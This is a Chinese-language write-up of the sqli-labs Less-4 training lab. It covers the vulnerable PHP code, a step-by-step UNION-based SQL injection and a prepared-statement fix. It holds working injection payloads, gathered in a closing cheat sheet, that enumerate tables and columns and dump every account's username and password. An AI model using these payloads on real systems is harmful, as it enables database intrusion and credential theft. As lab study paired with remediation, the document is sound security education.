# sqli-labs Less-4 Writeup

- 日期：2026-12-20
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：双引号字符型注入（带括号）/ 联合查询注入
- 状态：已完成

## 1. 一句话结论

这关把单引号换成了双引号（第 28 行在输入两边拼上 `"`），外层仍带括号，所以闭合要补 `")` 再加 `--+`。漏洞点在：

```php
28  $id = '"' . $id . '"';
29  $sql="SELECT * FROM users WHERE id=($id) LIMIT 0,1";
```

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-4/?id=____`

关键代码：

```php
20  $id=$_GET['id'];
28  $id = '"' . $id . '"';
29  $sql="SELECT * FROM users WHERE id=($id) LIMIT 0,1";
30  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
31  $row = mysqli_fetch_array($result);
...
37  echo 'Your Login name:'. $row['username'];
39  echo 'Your Password:' .$row['password'];
```

我的理解：

- `$_GET['id']`：获取 URL 里面的 ID
- 第 28 行 `$id = '"' . $id . '"';` 和第 29 行 `id=($id)`：第 28 行给输入两边各拼了一个双引号，实际模板是 `id=("$id")`，闭合要补 `")`，然后再加 `--+`
- `mysqli_query(...)` / `mysqli_fetch_array(...)`：执行语句，只取第一行
- 页面 echo 的两个字段：回显第 2、3 列

报错分支：

```php
44  print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
```

它在当前环境里为什么**看不到报错内容**：第 16 行 `error_reporting(0)` 把输出关掉了；同时 PHP 8.4 里 mysqli 默认在查询出错时抛 `mysqli_sql_exception` 异常，这是未捕获的致命错误，被 `error_reporting(0)` 压住不显示，页面就空白，第 44 行 `print_r` 分支根本走不到。想看报错：去掉 `error_reporting(0)`（会看到 Fatal error 异常信息），或在查询前加 `mysqli_report(MYSQLI_REPORT_OFF);` 让查询出错只返回 false，才会走到第 44 行。

## 3. 复现步骤

> 「参数」列只写 `id=` 后面的内容，方便别人复现。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | 正常输出 | 页面能够被正常访问 |
| 2 | 加单引号对照 | `1'` | 正常输出 | 单引号被包在双引号字符串里，没破坏 SQL；`"1'"` 被 MySQL 转成数字 1，假阳性，不是注入成功 |
| 3 | 加双引号 | `1"` | 只有 welcome | 双引号闭合了字符串，但外层括号和尾巴没配平，语法错误 |
| 4 | 双引号加右括号 | `1")` | 只有 welcome | 字符串和括号都闭合了，但页面尾巴 `") LIMIT 0,1` 还挂在后面，引号不配对 |
| 5 | 注释掉尾巴 | `1") --+` | 正常输出 | `--+` 把尾巴 `") LIMIT 0,1` 注释掉，引号括号全配平，这才是正确闭合 |
| 6 | 假阳性演示 | `1' order by 4 --+` | 正常输出 | 单引号没闭合成功，整串仍在双引号字符串里被转成 1，正常回显不代表闭合正确 |
| 7 | 判断列数 | `1") order by 3 --+` / `1") order by 4 --+` | 3 正常输出，4 只有 welcome | 只有三列，所以 3 正常输出，4 语句错误 |
| 8 | 找回显位 | `-1") union select 1,2,3 --+` | username=2，password=3 | -1 本身查不到结果，union 拼上去一行 1,2,3，输出的就是这一行的第 2、3 列 |
| 9 | 查库名 | `-1") union select 1,database(),3 --+` | security，3 | 逻辑同 123，只是把第 2 列换成函数，select 时函数执行，回显库名 |
| 10 | 查表名 | `-1") union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` | emails,uagents,referers,users | security 库里的四张表名 |
| 11 | 查列名 | `-1") union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` | id,username,password | 限定当前库后只返回 users 的三列；不加 `table_schema=database()` 会把另外两张同名表一起查出来 |
| 12 | 取数据 | `-1") union select 1,group_concat(username,0x3a,password),3 from users --+` | 13 组账号密码 | 0x3a 是冒号的十六进制写法，输出结果为 账号:密码 |

## 4. 原理解释（不看笔记，用自己的话答）

1. 这关的输入被 PHP 做了什么处理？实际 SQL 模板是什么，为什么闭合要补 `")` 而不是 `'` 或 `')`？
   答：第 28 行用 `.` 在输入两边各拼了一个双引号（这是字符串拼接，不是预处理），第 29 行再套进括号，实际模板是 `id=("$id")`。字符串由双引号包着、外面还有括号，所以要补双引号 `"` 和右括号 `)` 才能闭合，也就是 `")`；单引号在这层双引号字符串里只是普通字符。
2. 为什么 `1'` 甚至 `1' order by 4 --+` 也会回显 `Dumb / Dumb`？这说明“正常回显 = 闭合正确”可靠吗？要怎样确认闭合真的成功？
   答：简单来说就是这个单引号没有造成 SQL 被注入破坏，SQL 本质正常查了 1，MySQL 把 `"1'..."` 转成数字 1，后面的全丢弃，所以照常回显 Dumb。说明“正常回显 = 闭合正确”不可靠。要确认闭合真的成功，得看输入有没有造成结构性变化：比如 `-1") union select 1,2,3 --+` 回显 2/3，或 `1") order by 4 --+` 变成空白。
3. 为什么 `1") --+` 能恢复正常？`--+` 把哪一段变成注释，不写会怎样？这关的 `--+` 能省吗？
   答：`--+` 把 `$id` 之后页面自带的 `") LIMIT 0,1` 整段注释掉，拼出来是 `SELECT * FROM users WHERE id=("1") -- ") LIMIT 0,1`，引号和括号正好配平。不写的话尾巴里的 `"` 会开启一个没闭合的字符串，语法错误整页空白。所以这关的 `--+` 不能省。
4. 把 Less-3 的 `1') --+` 拿到这关也能回显 Dumb，但它为什么不是正确闭合？
   答：因为它就是第 2 题说的假阳性：`1') --+` 被包在双引号字符串里变成 `"1') --+"`，`'` 不是这关的闭合符号，整串被转成数字 1 才回显 Dumb，并没有任何 SQL 被执行。
5. 看列数时为什么必须用 `1") order by 4 --+`，而不能用 `1' order by 4 --+`？
   答：因为 `1'` 是假注入的结构（整串被转成数字 1，`order by 4` 只是字符串里的普通文字）；`1")` 才是正确闭合，`order by 4` 才会被当成 SQL 执行、因没有第 4 列而报错空白。
6. 页面标题写着“Error Based”，为什么这里看不到报错？和 Less-2、Less-3 的原因一样吗？
   答：原因一样：`error_reporting(0)` 关掉了报错显示，且 PHP 8.4 下 mysqli 出错直接抛 `mysqli_sql_exception` 异常中止，第 44 行 `print_r(mysqli_error())` 走不到。

## 5. 漏洞根因与修复

- 根因（一句话）：`$sql="SELECT * FROM users WHERE id=($id) LIMIT 0,1";` 把输入拼进 SQL 执行（第 28 行只是给它包了一层双引号，不是防护），补上 `")` 和 `--+` 就能逃出字符串执行注入。
- 修复：预处理语句思路和 Less-1~Less-3 一致。这关 `$id` 被双引号包了一层，PDO 写法还需要调整吗？
  我的回答：不需要，双引号来源于 28 行，替换为预处理方案后 28、29 行都不需要。实测把 `-1") union select 1,2,3 -- ` 作为值传入只返回 false，不会执行注入。

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'Your Login name: ' . $row['username'];
    echo '<br>';
    echo 'Your Password: ' . $row['password'];
} else {
    echo '用户不存在';
}
```

- 其他加固：与 Less-1 相同（密码加盐哈希存储、数据库账号只授业务库最小权限、关闭报错回显）。

## 6. 收获与遗留问题

- 收获：发现了正常回显≠闭合可靠。
- 回看：需要更清晰理解修复部分。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-4/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 正常访问 | `1` |
| 假阳性对照 | `1'` / `1' order by 4 --+`（都会回显 Dumb） |
| 闭合对照 | `1"` / `1")` / `1") --+` |
| 判断列数 | `1") order by 3 --+`（正常）/ `1") order by 4 --+`（空白） |
| 找会回显的列 | `-1") union select 1,2,3 --+` |
| 查当前库 | `-1") union select 1,database(),3 --+` |
| 查库里的表 | `-1") union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` |
| 查 `users` 的列 | `-1") union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` |
| 一次拖出全部账号密码 | `-1") union select 1,group_concat(username,0x3a,password),3 from users --+` |

要点备忘：
- 闭合方式：`")`（模板为 `id=("$id")`，补双引号和右括号，再加 `--+`）
- ⚠️ 这关的坑：`1'`、`1' order by 4 --+`、`1') --+` 都会回显 Dumb/Dumb，是 MySQL 把 `"1..."` 转成数字 1 的假阳性；必须用 `-1") union select 1,2,3 --+` 看到 2/3 才能确认闭合成功
- 结果 3 列，回显位第 2、3 列，当前库 `security`；
- `-1` 让前半句查空，union 行才排到第一行被 `LIMIT 0,1` 取到；
- 跳出闭合后，`union select` 之后的部分与 Less-1~Less-3 完全一样。
